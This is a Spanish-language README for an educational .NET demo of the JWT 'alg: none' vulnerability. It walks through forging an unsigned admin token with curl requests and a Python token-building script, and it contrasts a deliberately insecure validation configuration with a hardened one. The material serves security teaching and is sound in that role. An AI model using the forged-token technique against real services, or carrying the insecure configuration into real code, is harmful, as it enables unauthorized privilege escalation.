# 🔐 JWT Security Demo - Vulnerabilidad de Algoritmo "none"

## 📋 Descripción

Este proyecto demuestra una vulnerabilidad crítica en la implementación de JWT donde el backend **acepta tokens con algoritmo "none"**, permitiendo que un atacante acceda a rutas protegidas sin necesidad de conocer la clave secreta.

## 🎯 Vulnerabilidad: JWT con Algoritmo "none"

### ❌ ¿Cuál es el problema?

La especificación JWT permite el algoritmo "none" para tokens no firmados. Sin embargo, **nunca debe aceptarse en producción**. El error ocurre cuando:

1. El backend **no valida el algoritmo** del JWT antes de procesarlo
2. La configuración de validación tiene `RequireSignedTokens = false`
3. No se especifica `ValidAlgorithms` en los parámetros de validación
4. `ValidateIssuerSigningKey = false` permite tokens sin firma válida

### 🔓 ¿Cómo funciona el ataque?

```
1. Atacante obtiene un JWT válido (o lo inspecciona de tráfico)
2. Decodifica el JWT y modifica el payload (ej: cambiar role a "Admin")
3. Cambia el header del JWT: {"alg": "none", "typ": "JWT"}
4. Elimina la firma (tercera parte del JWT)
5. Envía el token modificado al servidor
6. Servidor vulnerable ACEPTA el token sin verificar la firma
7. ✅ Acceso concedido a ruta protegida
```

## 🏗️ Estructura del Proyecto

```
JwtSecurityDemo/
├── Controllers/
│   ├── VulnerableAuthController.cs  ❌ Implementación VULNERABLE
│   ├── SecureAuthController.cs      ✅ Implementación SEGURA
│   └── AdminController.cs           🎯 Rutas protegidas de prueba
├── Models/
│   ├── LoginRequest.cs
│   ├── User.cs
│   └── AuthResponse.cs
├── Program.cs
└── README.md
```

## 🚀 Instrucciones de Uso

### Opción 1: Interfaz Web (Recomendado) 🌐

1. **Iniciar el servidor:**
```bash
cd JwtSecurityDemo
dotnet run
```

2. **Abrir en el navegador:**
```
http://localhost:5000
```

3. **Seguir las fases guiadas en pantalla:**
   - La interfaz web te guiará paso a paso
   - Podrás ver los tokens decodificados
   - Resultados visuales en tiempo real
   - No necesitas escribir comandos

### Opción 2: Línea de Comandos 💻

Si prefieres usar cURL o PowerShell, consulta [GUIA_PRUEBAS.md](GUIA_PRUEBAS.md)

### 2. Usuarios de prueba

| Usuario | Contraseña | Rol   |
|---------|-----------|-------|
| usuario | 123456    | User  |
| admin   | admin123  | Admin |

## 🧪 Demostración de la Vulnerabilidad

### Paso 1: Obtener un token legítimo (como usuario normal)

```bash
curl -X POST http://localhost:5000/api/vulnerableauth/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"usuario\",\"password\":\"123456\"}"
```

Respuesta:
```json
{
  "success": true,
  "message": "Login exitoso como usuario",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IlVzZXIiLCJqdGkiOiI...signature..."
}
```

### Paso 2: Decodificar el JWT (usar jwt.io o decodificar manualmente)

**Header original:**
```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

**Payload original:**
```json
{
  "nameid": "1",
  "unique_name": "usuario",
  "role": "User",  // ⬅️ Rol actual
  "jti": "..."
}
```

### Paso 3: Crear token malicioso con algoritmo "none"

**Nuevo Header:**
```json
{
  "alg": "none",  // ⬅️ Cambio crítico
  "typ": "JWT"
}
```

**Nuevo Payload (modificado):**
```json
{
  "nameid": "1",
  "unique_name": "usuario",
  "role": "Admin",  // ⬅️ Escalado a Admin
  "jti": "..."
}
```

**Token malicioso construido:**
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIn0.
```
(Sin firma - termina con solo un punto)

### Paso 4: Intentar acceder a ruta de administrador

**❌ Con endpoint VULNERABLE:**
```bash
curl -X GET http://localhost:5000/api/admin/vulnerable \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIn0."
```

**Resultado:** ✅ **ACCESO CONCEDIDO** (Vulnerabilidad explotada)

```json
{
  "message": "✅ Bienvenido al panel de administración (VULNERABLE)",
  "username": "usuario",
  "role": "Admin",
  "data": {
    "users": 150,
    "revenue": "$125,000",
    "orders": 1234
  }
}
```

**✅ Con endpoint SEGURO:**
```bash
curl -X GET http://localhost:5000/api/admin/secure \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIn0."
```

**Resultado:** 🚫 **ACCESO DENEGADO** (Ataque bloqueado)

```json
{
  "message": "🚫 Algoritmo de firma no permitido"
}
```

## 🔍 Comparación: Vulnerable vs Seguro

### ❌ CÓDIGO VULNERABLE

**Archivo:** `VulnerableAuthController.cs` (líneas 77-94)

```csharp
var validationParameters = new TokenValidationParameters
{
    ValidateIssuer = true,
    ValidateAudience = true,
    ValidateLifetime = false,
    ValidateIssuerSigningKey = false, // ❌ PROBLEMA 1: No valida la firma
    ValidIssuer = _configuration["Jwt:Issuer"],
    ValidAudience = _configuration["Jwt:Audience"],
    IssuerSigningKey = new SymmetricSecurityKey(key),
    
    // ❌ PROBLEMA 2: No especifica algoritmos permitidos
    // Al no definir ValidAlgorithms, acepta CUALQUIER algoritmo
    
    RequireSignedTokens = false // ❌ PROBLEMA 3: Acepta tokens sin firma
};

var principal = tokenHandler.ValidateToken(token, validationParameters, out _);
// ⬆️ Token con "alg: none" es aceptado sin verificación
```

**Errores críticos:**
1. ❌ `ValidateIssuerSigningKey = false` - No verifica la firma
2. ❌ No define `ValidAlgorithms` - Acepta cualquier algoritmo
3. ❌ `RequireSignedTokens = false` - Permite tokens sin firma

### ✅ CÓDIGO SEGURO

**Archivo:** `SecureAuthController.cs` (líneas 63-112)

```csharp
// ✅ CORRECCIÓN 1: Verificar el algoritmo ANTES de validar
var handler = new JwtSecurityTokenHandler();
var jsonToken = handler.ReadToken(token) as JwtSecurityToken;

if (jsonToken.Header.Alg.Equals("none", StringComparison.OrdinalIgnoreCase))
{
    _logger.LogWarning($"🚫 Intento de ataque detectado: JWT con algoritmo 'none' rechazado");
    return Unauthorized(new { message = "Algoritmo de firma no permitido" });
}

// ✅ CORRECCIÓN 2: Configuración segura
var validationParameters = new TokenValidationParameters
{
    ValidateIssuer = true,
    ValidateAudience = true,
    ValidateLifetime = true,
    ValidateIssuerSigningKey = true, // ✅ Validar la firma
    ValidIssuer = _configuration["Jwt:Issuer"],
    ValidAudience = _configuration["Jwt:Audience"],
    IssuerSigningKey = new SymmetricSecurityKey(key),
    
    // ✅ CRÍTICO: Especificar SOLO algoritmos permitidos
    ValidAlgorithms = new[] { SecurityAlgorithms.HmacSha256 },
    
    RequireSignedTokens = true, // ✅ Requerir firma
    ClockSkew = TimeSpan.Zero
};

var principal = handler.ValidateToken(token, validationParameters, out var validatedToken);

// ✅ CORRECCIÓN 3: Verificación adicional post-validación
var jwtToken = validatedToken as JwtSecurityToken;
if (!jwtToken.Header.Alg.Equals(SecurityAlgorithms.HmacSha256, StringComparison.Ordinal))
{
    return Unauthorized(new { message = "Algoritmo de firma no válido" });
}
```

**Correcciones aplicadas:**
1. ✅ Verificación del algoritmo ANTES de validar el token
2. ✅ `ValidateIssuerSigningKey = true` - Valida la firma
3. ✅ `ValidAlgorithms` especificado - Solo acepta HS256
4. ✅ `RequireSignedTokens = true` - Requiere tokens firmados
5. ✅ Verificación adicional DESPUÉS de validar

## 📊 Endpoints de la API

### Autenticación Vulnerable

| Método | Endpoint | Descripción |
|--------|----------|-------------|
| POST | `/api/vulnerableauth/login` | Login que genera JWT |
| GET | `/api/vulnerableauth/validate` | Valida JWT (acepta "none") |

### Autenticación Segura

| Método | Endpoint | Descripción |
|--------|----------|-------------|
| POST | `/api/secureauth/login` | Login que genera JWT |
| GET | `/api/secureauth/validate` | Valida JWT (rechaza "none") |

### Rutas Protegidas

| Método | Endpoint | Descripción |
|--------|----------|-------------|
| GET | `/api/admin/vulnerable` | Panel admin vulnerable |
| GET | `/api/admin/secure` | Panel admin seguro |
| GET | `/api/admin/whoami/vulnerable` | Info usuario (vulnerable) |
| GET | `/api/admin/whoami/secure` | Info usuario (seguro) |

## 🛡️ Mejores Prácticas para Prevenir esta Vulnerabilidad

### 1. **Siempre validar el algoritmo**
```csharp
if (jsonToken.Header.Alg.Equals("none", StringComparison.OrdinalIgnoreCase))
{
    return Unauthorized();
}
```

### 2. **Especificar algoritmos permitidos**
```csharp
ValidAlgorithms = new[] { SecurityAlgorithms.HmacSha256 }
```

### 3. **Requerir tokens firmados**
```csharp
RequireSignedTokens = true,
ValidateIssuerSigningKey = true
```

### 4. **Usar bibliotecas actualizadas**
- Mantener `System.IdentityModel.Tokens.Jwt` actualizado
- Revisar configuraciones de seguridad regularmente

### 5. **Logging de seguridad**
```csharp
_logger.LogWarning($"🚫 Intento de ataque con algoritmo: {algorithm}");
```

## 🔧 Herramientas para Testing

### jwt.io
- Decodificar y modificar tokens: https://jwt.io

### Script Python para generar token "none"

```python
import base64
import json

# Header con algoritmo "none"
header = {"alg": "none", "typ": "JWT"}
header_encoded = base64.urlsafe_b64encode(
    json.dumps(header).encode()
).decode().rstrip("=")

# Payload modificado (cambiar role a Admin)
payload = {"unique_name": "usuario", "role": "Admin"}
payload_encoded = base64.urlsafe_b64encode(
    json.dumps(payload).encode()
).decode().rstrip("=")

# Token sin firma (termina con punto)
malicious_token = f"{header_encoded}.{payload_encoded}."
print(malicious_token)
```

## 📚 Referencias

- [CWE-347: Improper Verification of Cryptographic Signature](https://cwe.mitre.org/data/definitions/347.html)
- [OWASP JWT Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [RFC 7515 - JSON Web Signature (JWS)](https://tools.ietf.org/html/rfc7515)
- [Auth0 - Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)

## ⚠️ Advertencia

Este proyecto es solo para fines educativos. **NO usar el código vulnerable en producción**. Siempre implementar las validaciones de seguridad adecuadas.

## 🎓 Objetivos de Aprendizaje

✅ Comprender cómo funciona la vulnerabilidad JWT con algoritmo "none"  
✅ Identificar configuraciones inseguras en validación de JWT  
✅ Aplicar correcciones y mejores prácticas  
✅ Usar herramientas para testing de seguridad JWT  

---

**Desarrollado para demostración de vulnerabilidades de seguridad en aplicaciones .NET**
